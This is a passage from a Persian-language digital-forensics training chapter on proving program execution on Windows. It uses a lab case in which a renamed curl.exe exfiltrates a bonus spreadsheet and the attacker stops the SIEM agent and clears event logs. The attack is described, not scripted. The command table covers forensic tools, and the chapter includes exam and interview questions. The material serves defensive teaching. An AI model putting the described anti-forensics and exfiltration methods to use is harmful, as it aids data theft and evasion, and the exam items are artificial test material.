| ارسال فایل با HTTP ‏PUT | ‏T1048.003 Exfiltration Over Unencrypted Non-C2 Protocol |
| پاک کردن Sysmon و Security | ‏T1685.005 Clear Windows Event Logs |
| پاک کردن exe و ZIP | ‏T1070.004 File Deletion |

چرا C7 فقط «متوسط» است :
‏BAM می‌گوید SID، نه LogonId. اگر it.admin در 08:58 تا 09:07 ‏session دیگری ساخته بود، مثلا یک runas دوم، Security آن را داشت، ولی Security پاک شده.
چیزی که اطمینان را بالا می‌برد : حافظه در L2-03. اگر cmd.exe با PID 3260 در snapshot ‏10:41 هنوز بود یا نبود، و token‌های حاضر در حافظه.
چیزی که این‌جا داریم : LocalSessionManager فقط یک session تعاملی نشان می‌دهد، و RunMRU فقط یک runas دارد. این‌ها با یک session سازگارند، ولی آن را ثابت نمی‌کنند.

چرا C9 «ثابت نشده» است، حتی با این همه شاهد :
همه چیز در session کنسول `m.ahmadi` اتفاق افتاد. ولی :
- ‏4800 و 4801 (قفل صفحه) در Security بودند، اگر subcategory روشن بود. پاک شده‌اند.
- کسی که password ‏it.admin را داشت، ممکن است پشت میز باز خانم احمدی نشسته باشد.
- ‏RunMRU و UserAssist می‌گویند «در این پروفایل»، نه «این آدم».
جواب C9 از مصاحبه، کارت ورود، دوربین و این‌که چه کسانی password ‏it.admin را داشتند می‌آید. این کار HR و حقوقی است، با کمک تو، نه نتیجه‌ی تو.

### 4.4 متن جواب به مشتری

جواب را به زبان گزارش مشتری بنویس. نمونه به انگلیسی، چون قالب‌های L2-01 و L2-10 انگلیسی‌اند :

```text
INC-2027-002 - answer to legal, 2027-01-18 14:10 UTC - TLP:AMBER+STRICT
All times UTC. Evidence IDs refer to the case evidence log.

1. Existence (high confidence). A file named BonusCalc.exe existed on WS01 at
   C:\Users\m.ahmadi\Downloads\Q4_Bonus_Tool\ from 08:50:12 until it was deleted at 09:08:05.
   Its SHA1 matches the Windows built-in curl.exe. Sources: E-005 ($MFT, USN journal, Amcache).
2. Execution (high confidence). It ran twice: about 09:03:41 and about 09:05:51.
   Sources: E-005 (Prefetch, USN, PCA, UserAssist) and E-001 (network record at 09:05:52).
3. Accounts (high confidence for the account, not for the person).
   - 09:03:41: started from Windows Explorer in the session of CORP\m.ahmadi. It made no network connection.
   - 09:05:51: started from a command prompt running as CORP\it.admin, a shared IT administration account.
     It sent a file named Q4_Bonus_2026.xlsx (48,213 bytes, same size as the file in m.ahmadi's Finance folder)
     to 10.10.99.5. The server answered "501", but the bytes left the laptop.
   - The CORP\it.admin session was opened at 08:57:24 with "Run as" from inside the m.ahmadi console session.
     The same session stopped the security agent at 08:58 and cleared two event logs at 09:07.
4. Not established. Who was physically at the keyboard. The disk shows accounts and sessions, not people.
   The screen-lock events that could help were in the cleared Security log.
   Other people who know the CORP\it.admin password could have used the unlocked session.
5. Limits. Logs on WS01 were cleared at 09:07. The SIEM received nothing from WS01 between 08:58 and 09:30.
   Memory analysis (pending) may confirm whether only one CORP\it.admin session existed.
Recommendation: do not base a disciplinary decision on the disk evidence alone. Combine it with interviews,
badge and CCTV records, and the list of people who know the CORP\it.admin password (password reset at 09:55).
```

قبل از ارسال، هر زمان را با timeline چک کن. یک رقم اشتباه، مثلا 08:08:05 به‌جای 09:08:05، یعنی «فایل قبل از ساخته شدنش پاک شد»، و کل جواب بی‌اعتبار می‌شود.
در L2-10 ابزار `L2-10-report-lint.py` برای همین کنترل‌ها ساخته شد. اگر از آن استفاده می‌کنی، timeline همین بخش را به آن بده.
جمله‌ی آخر جواب، یعنی توصیه، بخشی از کار توست. تحلیل‌گر forensics تصمیم انضباطی نمی‌گیرد، ولی باید بگوید شاهدش برای چه تصمیمی کافی نیست.

### 4.5 تأیید

1. جدول 3.0 را با جواب مقایسه کن. هر ردیف جدول باید یا در جواب باشد، یا دلیلی داشته باشد که چرا نیست.
2. ‏hash همه‌ی evidence‌ها : روی SRV-LNX01 ‏`python3 L2-01-evidence-verify.py /cases/INC-2027-002`. انتظار : `5 items | OK 5 | MISMATCH 0 | MISSING 0`. اگر پوشه‌ی پرونده را از WS02 کپی نکرده‌ای، اول با `scp -r` بیاورش.
3. ‏peer review : یک نفر دیگر فقط CSV‌ها را بگیرد و جدول 4.3 را بدون دیدن جواب تو پر کند. هر ادعایی که او نتوانست بازسازی کند، ضعیف است.
4. آزمایش منفی : شبیه‌سازی را از snapshot ‏pre تکرار کن، ولی گام 4.5 (دابل‌کلیک) را حذف کن. انتظار : UserAssist و PCA برای BonusCalc خالی، Prefetch با RunCount 1، BAM فقط زیر it.admin. اگر UserAssist باز هم ردیف داشت، فهم تو از UserAssist اشتباه است.
5. آزمایش Shimcache : بعد از collection اول، WS01 را تمیز خاموش کن و یک collection دوم بگیر. BonusCalc باید حالا در Shimcache باشد. این را در بخش 10.4 به‌عنوان رفتاری که باید خودت ببینی آورده‌ام.
6. بعد از تمرین : `sc start WazuhSvc` روی WS01، rollback به snapshot ‏pre، و حذف `post_L202_20270118` فقط وقتی دیگر لازمش نداری. ‏image و snapshot داده‌ی تمرینی‌اند ولی با قواعد evidence نگهشان داشتی. حذفشان را در custody log ثبت کن، روی WS02 :
‏`C:\Cases\L2-01-New-EvidenceItem.ps1 -CaseId INC-2027-002 -CaseRoot C:\Cases\INC-2027-002 -ItemId E-004 -Action DESTROYED -From 'b.tehrani' -To 'none' -Note 'lab exercise closed, image and work copy deleted on the Proxmox host'`.
تأیید : یک ردیف تازه در `INC-2027-002-custody-log.csv`.

## 5. اشتباه‌های رایج و نکته‌های میدانی

- «پیدا نشد» به‌جای «اتفاق نیفتاد» : هر artifact شرایطی دارد که در آن نوشته نمی‌شود. قبل از نوشتن «اثری نیست»، بنویس کدام artifact، و چرا انتظار داشتی آن‌جا باشد.
- ‏Shimcache از ماشین روشن : entry‌های session فعلی روی دیسک نیستند. اول زمان آخرین shutdown را از System.evtx بخوان.
- زمان Shimcache به‌عنوان زمان اجرا : آن زمان `$SI LastModified` فایل است. در پرونده‌ی ما اکتبر 2026 بود، سه ماه قبل از رویداد.
- ‏Amcache به‌عنوان اثبات اجرا : Amcache وجود و هویت فایل را می‌دهد. اجرا را از Prefetch، UserAssist، PCA یا log بگیر.
- ‏hive بدون `.LOG1` و `.LOG2` : ساعت‌های آخر روی ماشین روشن هنوز در transaction log است. collection ای که فقط `NTUSER.DAT` را دارد، ممکن است UserAssist امروز را نداشته باشد.
- ‏LastWrite ‏key به‌عنوان زمان یک value : ‏RunMRU در 08:57:19 یعنی «key آخرین بار در 08:57:19 عوض شد». اگر چند value دارد، فقط یکی از آن‌ها در آن لحظه نوشته شده.
- ‏timestomp از روی «زمان تغییر قبل از ساخت» : ‏extract از ZIP همین را می‌سازد. نشانه‌ی قوی‌تر `SI<FN` است، و آن هم با ابزار‌هایی که هر دو را عوض می‌کنند دور زده می‌شود.
- ‏ZoneId به‌عنوان اثبات اجرا : ‏MotW فقط می‌گوید فایل از کجا آمد.
- اجرای ابزار روی ماشین مشکوک بدون ثبت زمان : از آن لحظه هر Prefetch و USN تازه، بخشی‌اش مال توست. زمان شروع و پایان کارت را در evidence log بنویس.
- یکی گرفتن «کاربر» و «آدم» : artifact‌ها حساب و session می‌دهند. گزارش تو ممکن است کسی را اخراج کند.
- نخواندن log پاک‌شده : بعد از 1102، log ادامه دارد. اولین event‌های بعد از پاک شدن اغلب خود مهاجم است.
- اعتماد به ترتیب پیش‌فرض CSV : هر ابزار به ترتیب خودش می‌نویسد. همیشه بر اساس زمان UTC مرتب کن و ستون معنای زمان را کنار آن نگه دار.
- فراموش کردن نسخه‌ی ابزار : PECmd یا EvtxECmd نسخه‌ی دیگر ممکن است ستون دیگری بدهد. `parse-log.txt` نسخه را ثبت می‌کند. آن را با گزارش نگه دار.
- ‏Defender روی ایستگاه تحلیل : collection را اسکن، قفل یا قرنطینه می‌کند. یک exclusion مستند برای پوشه‌ی پرونده.
- ‏KAPE رایگان در پروژه‌ی پولی : طبق license ‏Kroll مجاز نیست. Velociraptor یا license ‏Enterprise.
- ‏sync نکردن map‌های EvtxECmd : بدون map درست، `PayloadData` خالی یا بی‌نظم است و event مهم را رد می‌کنی. lab اینترنت ندارد، پس در پنجره‌ی build ‏sync کن.

نکته‌های میدانی :

- ‏Prefetch روی سرور : ‏Windows Server به‌طور پیش‌فرض Prefetch ندارد. روی سرور، بار اثبات اجرا روی Amcache، Shimcache، log و حافظه است. اگر مشتری سرور زیاد دارد، فعال کردن Prefetch را در hardening بحث کن.
- ‏agent خاموش، خودش یک alert است : در این پرونده rule ‏506 با level 3 تنها سرنخ بود. rule ‏102240 آن را به level 10 می‌برد.
- ‏only-future-events : در Wazuh، پیش‌فرض `<only-future-events>` برای eventchannel ‏`yes` است. یعنی وقتی agent دوباره روشن شود، event‌های زمان خاموشی را نمی‌فرستد. اگر می‌خواهی بفرستد، `no` بگذار، با هزینه‌ی یک موج event بعد از هر restart. در این پرونده فرقی نمی‌کرد، چون log قبل از روشن شدن agent پاک شد.
- ‏SRUM ‏dirty : تقریبا همیشه از ماشین روشن. ‏`esentutl /r sru /i` فقط روی کپی. روی evidence هرگز.
- ‏USN کوتاه است : روی کلاینت پرکار ممکن است فقط چند روز را نگه دارد. اگر حادثه قدیمی است، $J را زودتر از هر چیز دیگر بگیر.
- ‏BAM فقط آخرین زمان را دارد و حدود یک هفته می‌ماند. برای حادثه‌ی دو هفته قبل روی آن حساب نکن.
- اسم Prefetch و مسیر : یک exe از دو مسیر، دو .pf. اگر `CMD.EXE-xxxx.pf` دوم با hash ناآشنا دیدی، یعنی یک cmd.exe از مسیر دیگری اجرا شده. این خودش سرنخ است.

## 6. بینش‌های senior در برابر junior

### 6.1 ‏Shimcache خالی از ماشین روشن

موقعیت : ‏triage collection از یک لپ‌تاپ روشن. سؤال : ابزار X اجرا شد؟ در AppCompatCacheParser نیست.
‏junior : می‌نویسد «Shimcache اثری نشان نمی‌دهد» و این را به‌عنوان شاهد منفی در گزارش می‌آورد.
‏senior : اول آخرین shutdown را از Kernel-General 13 و 6006 در System.evtx می‌خواند و با زمان collection مقایسه می‌کند. اگر collection بعد از boot آخر است، Shimcache را برای امروز «بی‌شاهد» علامت می‌زند و می‌رود سراغ Prefetch، PCA و حافظه.
درس : Shimcache روی دیسک مال shutdown قبلی است، نه امروز.

### 6.2 دو اجرا، دو حساب

موقعیت : ‏exe در `Downloads` کاربر A. ‏UserAssist ‏A یک اجرا دارد. Prefetch دو اجرا.
‏junior : «کاربر A دو بار اجرا کرد». پوشه مال A است، UserAssist مال A است.
‏senior : تعداد را بین artifact‌ها مقایسه می‌کند. Prefetch ‏2، UserAssist ‏1، PCA ‏1 یعنی یکی از اجراها از Explorer نبود. بعد BAM را برای همه‌ی SID‌ها می‌خواند، نه فقط SID ‏A، و SRUM را. اجرای دوم زیر SID دیگری است.
درس : مالک پوشه، حسابی که اجرا کرده نیست. تعدادها را بین artifact‌ها تطبیق بده.

### 6.3 ‏log پاک‌شده هنوز حرف دارد

موقعیت : ‏1102 در Security و 104 در System. تیم می‌گوید «log پاک شده، از log چیزی نداریم».
‏junior : Security را کنار می‌گذارد.
‏senior : log را از 1102 به بعد می‌خواند، و log‌های دیگر را که پاک نشده‌اند. ‏SubjectLogonId در 1102 را با 4624 در SIEM وصل می‌کند. در Sysmon تازه دنبال دستورهای بعد از پاک شدن می‌گردد.
درس : پاک کردن log یک event است، با حساب و LogonId. و فقط log‌هایی پاک می‌شوند که مهاجم به آن‌ها فکر کرده.

### 6.4 ‏status 501 یعنی داده رفت

موقعیت : ‏Zeek یک PUT با جواب 501 نشان می‌دهد.
‏junior : «آپلود شکست خورد. ‏exfiltration رخ نداد».
‏senior : `request_body_len` و `orig_bytes` را می‌خواند و با اندازه‌ی فایل در $MFT مقایسه می‌کند. کد جواب کار سرور است، نه شبکه.
درس : بایت روی سیم را بشمار، نه status code را.

### 6.5 «کاربر» در گزارش

موقعیت : مشتری می‌پرسد «خانم احمدی این کار را کرد؟». همه‌ی artifact‌ها در پروفایل اوست.
‏junior : «بله، با اطمینان بالا».
‏senior : حساب و session را با اطمینان بالا می‌گوید، آدم را «ثابت نشده». می‌نویسد کدام شاهد دیگر لازم است : قفل صفحه، کارت، دوربین، و چه کسانی password حساب مشترک را داشتند. و این را قبل از این‌که کسی تصمیم بگیرد می‌گوید.
درس : دیسک حساب را ثابت می‌کند، نه آدم را. در پرونده‌ی انضباطی این فرق، فرق شغل یک نفر است.

### 6.6 کور شدن SIEM یک alert امنیتی است

موقعیت : ‏rule ‏506 ‏«agent stopped» با level 3 در صف. ‏Tier 1 آن را نویز می‌داند چون هفته‌ای چند بار در patch window می‌آید.
‏junior : می‌بندد، یا اصلا نمی‌بیند چون زیر `log_alert_level` نیست یا در dashboard فیلتر است.
‏senior : agent stop روی endpoint خارج از change window را مثل یک alert متوسط می‌بیند، و silence check را به‌عنوان کنترل دوم نگه می‌دارد. در این پرونده silence check بعد از 31 دقیقه پیدایش کرد. 506 همان ثانیه پیدا می‌کرد.
درس : مهاجم اول چشم را می‌بندد. توقف telemetry را مثل رویداد امنیتی tune کن، نه مثل مشکل فنی.

### 6.7 تحلیل روی ماشین مشکوک

موقعیت : مدیر می‌گوید «PECmd را روی خود لپ‌تاپ اجرا کن، سریع‌تر است».
‏junior : ابزار را روی ماشین کپی و اجرا می‌کند.
‏senior : اگر hypervisor یا image ممکن است، از آن استفاده می‌کند. اگر نه، collection با زمان شروع ثبت‌شده، و parse روی ایستگاه تحلیل. چون PECmd روی ماشین خودش یک .pf می‌سازد، و هر .pf تازه ممکن است .pf قدیمی را از فهرست 1024 تایی بیرون بیندازد.
درس : ابزار تحلیل را روی evidence اجرا نکن. روی کپی evidence اجرا کن.

## 7. خلاصه‌ی دستورها و query‌ها

| دستور یا query | ابزار | هدف | نمونه‌ی آماده (کجا) |
|---|---|---|---|
| ‏`qm snapshot ... --vmstate 1` | Proxmox | ‏snapshot با حافظه قبل از هر تغییر | ‏`qm snapshot 121 post_L202_20270118 --vmstate 1 --description "INC-2027-002 WS01 RAM+disk"` ‏(Proxmox host، root) |
| ‏`L2-02-pve-image-disk.sh` | ‏bash، dd، sha256sum | ‏image خام از snapshot با سه hash | ‏`L2-02-pve-image-disk.sh 121 post_L202_20270118 scsi0 /mnt/evidence/INC-2027-002 INC-2027-002` ‏(Proxmox host) |
| ‏`qm set ... ro=1` | Proxmox | وصل کردن کپی کاری image به VM تحلیل، فقط‌خواندنی | ‏`qm set 130 --scsi1 /mnt/evidence/INC-2027-002/work-WS01-scsi0.raw,ro=1` ‏(Proxmox host) |
| ‏`L2-02-collect-from-image.sh` | ‏ntfs-3g، cp، tar | ‏triage collection از image | ‏`L2-02-collect-from-image.sh /dev/sdb INC-2027-002 WS01 /cases/INC-2027-002` ‏(SRV-LNX01، root) |
| ‏`L2-02-Collect-WinTriage.ps1` | ‏VSS، robocopy، fsutil | ‏live triage بدون KAPE | ‏`.\L2-02-Collect-WinTriage.ps1 -CaseId INC-2027-002 -Destination E:\INC-2027-002` ‏(ماشین مشکوک، admin) |
| ‏`manage-bde -status` | Windows | وضعیت BitLocker قبل از image | ‏`manage-bde -status C:` ‏(ماشین مشکوک، admin) |
| ‏`L2-02-Invoke-EZParse.ps1` | ‏EZ tools | ‏parse همه‌ی artifact‌ها به CSV | ‏`.\L2-02-Invoke-EZParse.ps1 -SourceRoot C:\Cases\INC-2027-002\work\WS01-triage-20270118T110540Z\C -OutDir C:\Cases\INC-2027-002\parsed -Keywords bonuscalc,q4_bonus` ‏(WS02) |
| ‏`PECmd -f` / `-d` | PECmd | ‏Prefetch : تعداد و زمان اجرا، فایل‌های باز شده | ‏`PECmd.exe -d ...\C\Windows\Prefetch --csv C:\Cases\INC-2027-002\parsed\PECmd -q --mp -k bonuscalc` ‏(WS02) |
| ‏`AmcacheParser -f -i` | AmcacheParser | ‏SHA1، مسیر و metadata فایل | ‏`AmcacheParser.exe -f ...\Amcache.hve -i --csv C:\Cases\INC-2027-002\parsed\Amcache --mp` ‏(WS02) |
| ‏`AppCompatCacheParser -f -t` | AppCompatCacheParser | ‏Shimcache از SYSTEM | ‏`AppCompatCacheParser.exe -f ...\config\SYSTEM --csv C:\Cases\INC-2027-002\parsed\AppCompatCache -t` ‏(WS02) |
| ‏`MFTECmd -f $MFT` | MFTECmd | همه‌ی record‌های فایل، شامل پاک‌شده | ‏`MFTECmd.exe -f '...\C\$MFT' --csv C:\Cases\INC-2027-002\parsed\MFT --csvf MFT.csv` ‏(WS02) |
| ‏`MFTECmd -f $J -m $MFT` | MFTECmd | ‏USN با مسیر کامل | ‏`MFTECmd.exe -f '...\C\$Extend\$J' -m '...\C\$MFT' --csv C:\Cases\INC-2027-002\parsed\MFT --csvf UsnJrnl_J.csv` ‏(WS02) |
| ‏`MFTECmd --de` | MFTECmd | جزئیات یک entry | ‏`MFTECmd.exe -f '...\C\$MFT' --de 184212` ‏(WS02) |
| ‏`EvtxECmd -d` | EvtxECmd | همه‌ی event log‌ها به CSV با map | ‏`EvtxECmd.exe -d ...\winevt\Logs --csv C:\Cases\INC-2027-002\parsed\Evtx --csvf evtx.csv` ‏(WS02) |
| ‏`EvtxECmd --inc` | EvtxECmd | فقط چند Event ID | ‏`EvtxECmd.exe -f ...\Logs\Security.evtx --csv C:\Cases\INC-2027-002\parsed\Evtx --csvf sec.csv --inc 1102,4624,4634,4648` ‏(WS02) |
| ‏`EvtxECmd --sync` | EvtxECmd | به‌روز کردن map‌ها | ‏`EvtxECmd.exe --sync` ‏(WS02، در پنجره‌ی build) |
| ‏`RECmd --bn` | RECmd | ‏UserAssist، BAM، RunMRU و بقیه با batch | ‏`RECmd.exe --bn ...\BatchExamples\Kroll_Batch.reb -d ...\C --csv C:\Cases\INC-2027-002\parsed\RECmd` ‏(WS02) |
| ‏`SBECmd -d` | SBECmd | ‏ShellBags | ‏`SBECmd.exe -d ...\C\Users --csv C:\Cases\INC-2027-002\parsed\SBECmd` ‏(WS02) |
| ‏`LECmd -d` | LECmd | ‏LNK‌ها | ‏`LECmd.exe -d ...\C\Users --csv C:\Cases\INC-2027-002\parsed\LECmd -q` ‏(WS02) |
| ‏`JLECmd -d` | JLECmd | ‏Jump List‌ها | ‏`JLECmd.exe -d ...\C\Users --csv C:\Cases\INC-2027-002\parsed\JLECmd -q` ‏(WS02) |
| ‏`SrumECmd -f -r` | SrumECmd | مصرف شبکه و CPU برای هر برنامه و SID | ‏`SrumECmd.exe -f C:\Cases\INC-2027-002\parsed\_work\sru\SRUDB.dat -r ...\config\SOFTWARE --csv C:\Cases\INC-2027-002\parsed\SRUM` ‏(WS02) |
| ‏`esentutl /r sru /i` | Windows | بازیابی پایگاه SRUM ‏dirty | ‏`cd C:\Cases\INC-2027-002\parsed\_work\sru; esentutl /r sru /i` ‏(WS02، فقط روی کپی) |
| ‏`Import-Csv ... Where-Object` | PowerShell | فیلتر سریع CSV | ‏`Import-Csv C:\Cases\INC-2027-002\parsed\MFT\MFT.csv \| Where-Object FileName -match 'bonus'` ‏(WS02) |
| ‏`L2-02-merge-timeline.py` | Python | ‏mini timeline از همه‌ی CSV‌ها | ‏`python3 L2-02-merge-timeline.py /cases/INC-2027-002/parsed out.csv --start 2027-01-18T08:20:00 --end 2027-01-18T10:45:00 --keyword bonuscalc` ‏(SRV-LNX01) |
| ‏Wazuh Discover | Wazuh | آخرین event‌های host پیش از کوری | ‏`agent.name:"WS01" AND (rule.id:506 OR data.win.system.eventID:(4624 OR 4648 OR 4672))` ‏(Wazuh dashboard) |
| ‏SO Hunt | Security Onion | ترافیک HTTP از host به مقصد مشکوک | ‏`event.dataset:http AND source.ip:10.10.10.21 AND destination.ip:10.10.99.5 \| groupby http.method http.uri http.useragent` ‏(SOC) |
| ‏`Get-FileHash -Algorithm SHA1` | PowerShell | ‏hash مرجع برای مقایسه با Amcache | ‏`Get-FileHash -Algorithm SHA1 C:\Windows\System32\curl.exe` ‏(WS02، همان build) |
| ‏`L2-01-evidence-verify.py` | Python | بررسی hash همه‌ی evidence‌ها | ‏`python3 L2-01-evidence-verify.py /cases/INC-2027-002` ‏(SRV-LNX01) |

در جدول، `...\C` یعنی `C:\Cases\INC-2027-002\work\WS01-triage-20270118T110540Z\C`. مسیرهای `$MFT` و `$J` در PowerShell داخل single quote.

## 8. سؤال‌های امتحان

جواب‌ها در «کلید جواب امتحان» در انتهای فصل است. اول خودت حل کن.

**سؤال 1 (چندگزینه‌ای، آسان)** : کدام artifact وجود و هویت یک فایل را ثابت می‌کند ولی به‌تنهایی اجرا را نه؟
الف) Prefetch ب) Amcache ج) UserAssist د) PCA

**سؤال 2 (چندگزینه‌ای، آسان)** : زمانی که AppCompatCacheParser برای هر entry ‏Shimcache نشان می‌دهد چیست؟
الف) آخرین اجرا ب) اولین اجرا ج) `$SI LastModified` خود فایل د) ‏LastWrite کلید AppCompatCache

**سؤال 3 (چندگزینه‌ای)** : ‏BAM در کدام hive و زیر چه کلیدی است؟
الف) NTUSER.DAT، `Software\Microsoft\Windows\CurrentVersion\Explorer\BAM`
ب) SYSTEM، `Services\bam\State\UserSettings\<SID>`
ج) SOFTWARE، `Microsoft\Windows NT\CurrentVersion\BAM`
د) Amcache.hve، `Root\BAM`

**سؤال 4 (کوتاه)** : روی کدام نسخه‌ی Windows ‏Prefetch به‌طور پیش‌فرض خاموش است، و این برای اثبات اجرا روی DC01 چه معنایی دارد؟

**سؤال 5 (کوتاه)** : چرا دستور `del` در Prefetch اثری ندارد، ولی `wevtutil` دارد؟

**سؤال 6 (کوتاه)** : ‏PCA چه نوع اجرایی را ثبت می‌کند، از کدام نسخه‌ی Windows، و فایل اصلی‌اش کجاست؟

**سؤال 7 (کوتاه)** : در MFTECmd کدام سوییچ باعث می‌شود خروجی $J مسیر کامل پوشه‌ی پدر را داشته باشد، و ورودی آن چیست؟

**سؤال 8 (کوتاه)** : چرا در collection از ماشین روشن باید `.LOG1` و `.LOG2` را کنار hive‌ها بگیری؟

**سؤال 9 (خواندن log)** : این ردیف MFTECmd را بخوان. چه برداشتی داری و قدم بعدی چیست؟

```text
FileName         : svchost-update.exe
ParentPath       : .\ProgramData\Microsoft\Crypto
InUse            : True
Created0x10      : 2019-12-07 09:09:41.0000000
Created0x30      : 2027-02-03 11:40:19.3351024
LastModified0x10 : 2019-12-07 09:09:41.0000000
SI<FN            : True
uSecZeros        : True
```

**سؤال 10 (خواندن log)** : خروجی PECmd برای یک فایل : `Run count: 23`، `Last run: 2027-02-10 08:14:02` و هفت زمان قبلی که قدیمی‌ترینشان `2027-02-06 07:55:13` است. فایل .pf در `2026-11-02 10:21:40` ساخته شده. کاربر می‌گوید «اولین بار 6 فوریه اجرایش کردم». درست است؟

**سؤال 11 (خواندن log)** : این خروجی BAM از WS02 است. برنامه‌ی `psexec64.exe` در 14:22 زیر کدام حساب فعال بود، و چه چیزی را از این جدول نمی‌توانی بگویی؟

```text
SID ...-1143  \Device\HarddiskVolume3\Users\s.rahimi\Downloads\psexec64.exe    2027-02-11 14:02:10
SID ...-1151  \Device\HarddiskVolume3\Users\s.rahimi\Downloads\psexec64.exe    2027-02-11 14:22:48
```

**سؤال 12 (خواندن log)** : در System.evtx ‏WS01 دو event پشت هم داری : `Kernel-General 13` در `2027-01-15 17:02:13` و `Kernel-General 12` در `2027-01-18 08:20:41`. collection در `2027-01-18 11:05` از snapshot ماشین روشن گرفته شده. Shimcache این collection درباره‌ی چه بازه‌ای شاهد است؟

**سؤال 13 (نوشتن query)** : در Wazuh Discover یک query بنویس که همه‌ی پاک شدن‌های log روی WS01 و WS02 را در 7 روز گذشته پیدا کند.

**سؤال 14 (نوشتن rule)** : یک rule ‏Sigma بنویس که اجرای `fsutil` با هر نام فایل دیگری را پیدا کند (یعنی fsutil تغییرنام‌یافته).

**سؤال 15 (نوشتن دستور)** : دستور کامل EvtxECmd را بنویس که فقط 1102، 104، 4624 و 4634 را از پوشه‌ی log‌های collection پرونده‌ی INC-2027-002 به یک CSV به نام `logon-clear.csv` ببرد.

**سؤال 16 (سناریو 1)** : یک لپ‌تاپ فیزیکی با BitLocker، خاموش، در کشوی میز کارمندی که در مرخصی است. سؤال : آیا ابزاری به نام `rclone.exe` روی آن اجرا شده؟ ‏acquisition را قدم به قدم برنامه‌ریزی کن و بگو کدام artifact در این حالت بهتر از ماشین روشن است و کدام را از دست داده‌ای.

**سؤال 17 (سناریو 2)** : مشتری بدون EDR می‌پرسد آیا `AnyDesk.exe` حدود 35 روز پیش روی یک کلاینت Windows 11 اجرا شده. کدام artifact‌ها احتمالا هنوز هستند، کدام احتمالا نیستند، و یک منبع بیرون از فهرست این فصل که باید ببینی چیست؟

**سؤال 18 (از بینش 6.1، سبک مصاحبه)** : ‏CISO می‌گوید : «Shimcache اسم ابزار را ندارد. پرونده را ببندیم.» collection از ماشین روشن است. چه جوابی می‌دهی و چه چیزی را اول چک می‌کنی؟

**سؤال 19 (از بینش 6.2، سبک مصاحبه)** : ‏UserAssist کاربر A یک اجرا برای یک exe در Downloads او نشان می‌دهد، Prefetch دو اجرا. چه نتیجه‌ای می‌گیری و قدم بعدی چیست؟

**سؤال 20 (از بینش‌های 6.4 و 6.5، سبک مصاحبه)** : در گزارش یک همکار نوشته : «کاربر m.ahmadi فایل را آپلود کرد، ولی آپلود با خطای 501 شکست خورد و داده‌ای خارج نشد.» دو اشکال این جمله را بگو و جمله‌ی درست را بنویس.

## 9. سؤال‌های مصاحبه

جواب‌ها در «کلید جواب مصاحبه» در انتهای فصل، بعد از کلید امتحان.

1. ‏[L1] فرق Prefetch و Amcache در این‌که هر کدام چه چیزی را ثابت می‌کنند چیست؟
2. ‏[L1] ‏USN journal چیست و در یک timeline چه به آن اضافه می‌کند؟
3. ‏[L2] ‏walk me through : روی یک لپ‌تاپ Windows 11 بدون EDR ثابت کن یک برنامه اجرا شده، کی، و با کدام حساب.
4. ‏[L2] کاربری می‌گوید «من هرگز آن فایل را اجرا نکردم». اول چه چیزی را چک می‌کنی؟
5. ‏[L2] ‏Shimcache فایل را نشان می‌دهد. پس اجرا شده، درست است؟
6. ‏[L2] ‏agent یک endpoint سی دقیقه است چیزی نفرستاده. چه می‌کنی؟
7. ‏[L2] ‏timestomp را چطور تشخیص می‌دهی، و کدام نشانه‌ها گمراه‌کننده‌اند؟
8. ‏[L2] از یک VM و از یک لپ‌تاپ فیزیکی با BitLocker چطور evidence دیسک می‌گیری؟ فرقشان چیست؟
9. ‏[L3] ‏Security log پاک شده. یکی از تیم می‌گوید «پس درباره‌ی logon‌ها چیزی نداریم». موافقی؟
10. ‏[L3] برای 200 endpoint یک triage collection پیش‌فرض طراحی کن. چه چیزی جمع می‌کنی، با چه ابزاری، و چه محدودیت حقوقی و license ای را در نظر می‌گیری؟
11. ‏[L3] ‏image کامل در برابر triage collection. کی روی image کامل اصرار می‌کنی؟
12. ‏[L3] یافته‌ات ممکن است به اخراج یک کارمند برسد. عدم قطعیت را چطور به مدیر حقوقی منتقل می‌کنی؟
13. ‏[L2] از کار lab خودت مثالی بزن که یک artifact گمراهت کرد. چطور فهمیدی؟

## 10. افزوده‌ها

### 10.1 نسخه‌ها و baseline

این فصل «Web search: required» بود، بدون baseline check. نسخه‌های lab همان L1-03 و as-built هستند و عوض نشدند : Windows 11 24H2 ‏(26100)، Server 2022، Sysmon 15.21 با schema 4.91، Wazuh 4.14.11، Security Onion 2.4.211، Proxmox VE 9.3، ATT&CK v20.1.
نسخه‌ی ابزارهای Eric Zimmerman ‏(2026.11، ‏.NET 10) را در جلسه‌ی قبلی نوشتن این فصل از README و صفحه‌ی ابزارها خواندم. در این جلسه دوباره پیدایش نکردم. قبل از استفاده، نسخه را از `parse-log.txt` خودت بخوان (بخش 10.4).

### 10.2 افزوده‌ها

- **افزوده 1، rule‌های تازه بعد از پرونده** : در `L2-02-wazuh-rules.xml` سه rule اضافه شد : 102215 ‏(توقف یا تغییر سرویس Wazuh یا Sysmon از خط فرمان)، 102240 ‏(agent stopped، روی 506 با level 10)، 102241 ‏(4648 از حساب عادی با credential حساب admin). نسخه‌ی Sigma ‏102215 هم در `L2-02-sigma-rules.yml` آمد. دلیل : در INC-2027-002 تنها سرنخ زنده، یک event با level 3 بود.
- **افزوده 2، قالب جدول ادعا** : `L2-02-execution-claims-template.md`. همان جدول 4.3 به‌صورت قالب، با بخش «نبودن‌هایی که چک شد» و «anti-forensics». هر جواب «اجرا شد؟» از این جدول ساخته شود.
- **افزوده 3، session‌ها در timeline** : `L2-02-merge-timeline.py` حالا event‌های 21، 23، 24 و 25 از `TerminalServices-LocalSessionManager/Operational` را همیشه نگه می‌دارد. دلیل : وقتی Security پاک شده، این log تنها شاهد session‌های کنسول و RDP است. فیلتر بر اساس channel است، چون همین شماره‌ها در Sysmon معنای دیگری دارند.
- **افزوده 4، تمرین Shimcache بعد از shutdown** : بخش 4.5 گام 5. فقط با دیدن خودت این رفتار را باور کن.
- **افزوده 5، آزمایش منفی** : بخش 4.5 گام 4. تکرار شبیه‌سازی بدون دابل‌کلیک، برای این‌که بفهمی UserAssist و PCA واقعا چه چیزی را ثبت می‌کنند.
- **افزوده 6، تصمیم only-future-events** : فایل `L2-02-wazuh-agent-only-future-events.xml` با trade-off‌ها. در baseline ‏lab اعمال نشده. اگر اعمالش کردی، در as-built ثبتش کن.
- **افزوده 7، اصلاح فایل‌های قبلی همین فصل** : در `L2-02-Collect-WinTriage.ps1` بین نام تابع `Add-CollectItem` و آرگومان اولش فاصله نبود. فاصله اضافه شد. در `L2-02-Invoke-EZParse.ps1` مثال اجرا دیگر `CORP\it.admin` را پیشنهاد نمی‌کند.
